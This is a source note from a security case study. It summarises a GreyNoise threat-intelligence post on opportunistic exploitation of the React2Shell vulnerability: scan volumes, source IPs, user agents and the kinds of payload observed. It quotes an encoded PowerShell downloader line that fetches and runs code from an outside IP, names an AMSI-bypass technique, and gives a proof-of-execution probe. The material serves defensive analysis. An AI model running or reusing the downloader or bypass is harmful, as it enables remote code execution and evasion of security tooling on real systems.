# 10 — GreyNoise: opportunistic exploitation in the wild (5 Dec 2025, updated 7 Jan 2026)

- URL: https://www.greynoise.io/blog/cve-2025-55182-react2shell-opportunistic-exploitation-in-the-wild-what-the-greynoise-observation-grid-is-seeing-so-far
- Publisher: GreyNoise (boB Rudis)
- Published: 5 December 2025; updates 8 December 2025 and 7 January 2026
- Retrieved: 2026-12-28
- Role: the volume numbers and the "what the payloads actually do" analysis.

## Passages used

8 December update:

> A total of 362 unique IP addresses (as of 2025-12-08) were observed attempting to exploit the React2Shell vulnerability. Of these, 152 (≈ 42%) contained active payload data that could be analyzed.

Payload behaviour, in the post's list order: arithmetic calculations; `uname -a`, `whoami`, `hostname`; reverse-shell and downloader scripts; SSH key persistence; remote script execution (often PowerShell-encoded); `pwd`-style directory reconnaissance; both Unix `sh` and Windows `powershell`.

7 January update:

> The React2Shell campaign continues at a sustained, elevated pace. Since initial disclosure, the GreyNoise Observation Grid has recorded over 8.1 million attack sessions, with daily volumes stabilizing in the 300,000–400,000 range after peaking above 430,000 in late December.

> 8,163 Total IPs Observed Across Production & Research Sensors … 1,071 ASNs spanning 101 countries … over 70,000 unique payloads … 700 unique JA4H hashes … 340 unique JA4T hashes.

User agents seen: `Go-http-client/1.1`, a Chrome 60 string ending `Assetnote/1.0.0`, Safari 17.2.1, small volumes from aiohttp and python-requests.

Stage-2 detail: encoded PowerShell downloader `IEX (New-Object System.Net.Webclient).DownloadString('http://23[.]235[.]188[.]3:652/qMqSb')`, then a reflection AMSI bypass setting `System.Management.Automation.AmsiUtils.amsiInitFailed`.

## Why it matters for the case study

Every volume figure in §6 and in the hunting queries' "baseline numbers" block is from this post, as is the proof-of-execution arithmetic probe (`powershell -c "40138*41979"`) that the lab's `arith` mode imitates in JavaScript. The Assetnote user-agent is what the sample access log and the triage script's scanner list use.
